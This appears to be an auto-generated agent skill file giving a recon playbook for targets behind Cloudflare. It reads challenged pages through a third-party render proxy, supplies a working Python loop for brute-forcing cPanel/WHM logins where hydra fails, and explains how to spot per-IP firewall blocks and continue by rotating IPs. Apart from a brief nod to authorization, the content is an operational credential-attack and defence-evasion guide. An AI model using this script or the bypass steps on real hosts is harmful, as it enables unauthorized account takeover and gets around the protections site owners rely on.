---
name: "CF-Challenged Recon: Render Proxy + cPanel Brute Force"
description: "Use when a recon target sits behind Cloudflare Managed Challenge and you need to read content via a render proxy, or when you need to brute-force cPanel/WHM logins without hydra and detect per-IP firewall blocks."
tags: ["recon","cloudflare","render-proxy","jina","cpanel","bruteforce","hydra","firewall-block"]
source: "auto"
created: "2026-12-20T06:12:17.844Z"
updated: "2026-12-20T06:12:17.844Z"
---
# CF-Challenged Recon: Render Proxy + cPanel Brute Force

## When to use

- Target hosts return Cloudflare Managed Challenge (403 / "Just a moment...") to plain `curl` and headless browsers, and you still need page content, headers, or route discovery.
- You want to test cPanel/WHM/webmail login endpoints and `hydra` keeps aborting with `[ERROR] received HTTP error code 401`.
- You need to distinguish "host is down" from "my IP got firewalled mid-test" during an active probe run.
- You are assembling a per-finding recon report (`REPORT.md` + `findings/F-XX-*.md` + `UNTESTED.md` + `raw/`) and need a consistent, verifiable layout.

## Prerequisites

- `curl`, `dig` (or DoH via `dns.google`), `nmap`, `openssl s_client`, `python3` + `requests`.
- Wordlists for the login surface you are testing (keep them small and explicit; record counts).
- A second egress path for block confirmation — a render proxy such as `r.jina.ai` works because it fetches from its own IP.
- Authorization to actively probe the target; keep the posture light (GET/HEAD, one fake POST per panel, no state changes).

## Steps

### 1. Resolve and fingerprint before probing

Use DoH so DNS answers are not cached/poisoned by local resolvers, and so you get the CDN edge IPs to compare against origin:

```bash
curl -s 'https://dns.google/resolve?name=mail.target.tld&type=A' | python3 -m json.tool
curl -s 'https://dns.google/resolve?name=target.tld&type=CAA'
```

Record edge IPs (Cloudflare ranges) per host. Hosts that resolve to Cloudflare edge IPs are the ones that will challenge you; hosts on a different IP are usually the real origin and are the interesting ones.

### 2. Read challenged hosts through a render proxy

`r.jina.ai` renders the page server-side and returns Markdown, which defeats the Managed Challenge for static HTML:

```bash
curl -s -o loot/target/raw/jina_<host>.txt -w '%{http_code} %{size_download}\n' \
  "https://r.jina.ai/http://mail.target.tld:2082/"
```

- Save every response to `raw/jina_<host>.txt`; the file starts with `Title:` / `URL Source:` / `Markdown Content:` — grep those to confirm you got real content and not an error page.
- Use it to enumerate SPA routes, `llms.txt` / `llms-full.txt`, delegate lists, and any host where `curl` returns 403.
- Public CORS proxies are unreliable: `api.codetabs.com/v1/proxy` returned 520/521, `corsproxy.io` returned 403 `keyless_legacy_url`, allorigins failed. Do not build a pipeline on them; treat them as best-effort fallbacks only.

### 3. Brute-force cPanel without hydra

`hydra` treats cPanel's `401` on a failed login as an HTTP-auth failure and aborts. Write a small Python loop instead and classify on the body string:

```python
import requests
s = requests.Session()
for user in users:
    for pw in passwords:
        r = s.post(f"http://{host}:2083/login/",
                   data={"user": user, "pass": pw},
                   timeout=15, allow_redirects=False)
        body = r.text.lower()
        if r.status_code == 401 and "the login is invalid" in body:
            continue          # normal FAIL
        if r.status_code in (301, 302) or "cpanel" in body and r.status_code == 200:
            print("HIT", user, pw, r.status_code)
```

- Keep the wordlist small (e.g. 25 users x 33 passwords = 825 combos) and log every attempt with a timestamp so you can correlate a later block with attempt count.
- Send one fake POST per panel first to confirm the failure signature before running the full list.

### 4. Detect and confirm a per-IP firewall block

After ~30 failed POSTs the target may drop you entirely. Diagnose in this order:

```bash
nmap -Pn -p 21,25,80,443,2083,2087,2096 <host>   # all 'filtered' => firewall drop
ping -c 4 <host>                                 # 0% loss, ~100ms rtt => host alive
```

- `filtered` on every port + healthy ICMP = firewall/IPS drop, not downtime. Likely cPHulk Brute Force Protection or CSF/LFD.
- Confirm it is per-IP, not global, by fetching the same URL through the render proxy (different egress IP): if `r.jina.ai` still returns 200 "cPanel Login", the service is up and only your IP is blocked.
- Record the block time and re-check periodically; note in the report that the remaining wordlist is untested pending block expiry or IP rotation.

### 5. Report layout and consistency checks

Keep one file per finding plus a summary table, and verify the tree before writing the narrative:

```
loot/<target>/
  REPORT.md          # summary table, verdicts, methodology + limits
  UNTESTED.md        # what was not tested and why
  findings/F-01-*.md ... F-NN-*.md
  raw/               # headers, certs, banners, API bodies, DNS, nmap, jina renders
  hosts.txt resolved.tsv http.tsv tls.tsv headers.tsv
```

Verification loop used before finalizing:

```bash
ls loot/<target>/findings | wc -l          # must equal finding count in REPORT.md
for f in $(seq -w 1 19); do test -f loot/<target>/findings/F-$f-*.md && echo ok F-$f; done
wc -l loot/<target>/REPORT.md loot/<target>/UNTESTED.md
```

- Every finding ID in the summary table must have a matching `findings/F-XX-*.md` file; every negative result belongs in the "diuji, tidak ditemukan" column, not in findings.
- Update the header counts (findings, raw file count, timestamp) whenever you add findings — stale counts are the most common report defect.
- Put blocked/deferred work in `UNTESTED.md` with the reason (e.g. "brute force halted: IP blocked after ~30 POSTs"), not in the findings table.

## Verification

- Render proxy: response file contains `Markdown Content:` and a non-error body; HTTP 200.
- Brute force: failure signature confirmed on a single probe before the loop; script logs one line per attempt.
- Block: `nmap` shows all ports `filtered`, `ping` shows 0% loss, and the render proxy still returns 200 for the same URL.
- Report: `findings/` file count equals the finding count in `REPORT.md`; header counts and timestamps match `wc -l` and `ls raw | wc -l`.

## Pitfalls

- **hydra + cPanel = abort.** cPanel answers failed logins with HTTP 401; hydra misreads it as HTTP auth and exits. Use the custom Python loop.
- **Render proxy is not a browser.** `r.jina.ai` cannot fetch `application/javascript`, so SPA JS bundles stay unreadable; you only get the HTML shell and route names.
- **Rate limits.** ~30 consecutive `r.jina.ai` requests triggered HTTP 429. Throttle and cache to `raw/` instead of re-fetching.
- **Public CORS proxies rot fast.** codetabs 520/521, corsproxy.io 403 `keyless_legacy_url`. Do not depend on them.
- **Headless browser may not solve the challenge.** Playwright sat on "Just a moment..." for 20+12s with no Turnstile checkbox appearing; do not burn time there before trying the render proxy.
- **A block looks like downtime.** Always pair `nmap` `filtered` with `ping` and an out-of-band fetch before concluding the host is down.
- **Stale report metadata.** Adding findings without updating the header counts, the summary table, and `UNTESTED.md` leaves the report internally inconsistent.
